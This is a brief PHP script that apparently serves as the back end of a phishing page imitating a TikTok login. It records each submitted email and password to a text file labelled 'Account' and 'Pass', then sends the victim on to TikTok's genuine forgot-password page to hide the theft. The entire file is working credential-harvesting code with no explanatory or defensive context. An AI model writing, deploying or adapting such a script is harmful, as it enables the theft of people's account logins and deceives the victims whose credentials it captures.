<?php

file_put_contents("usernames.txt", "Account: " . $_POST['email'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://www.tiktok.com/login/email/forget-password');
exit();
?>
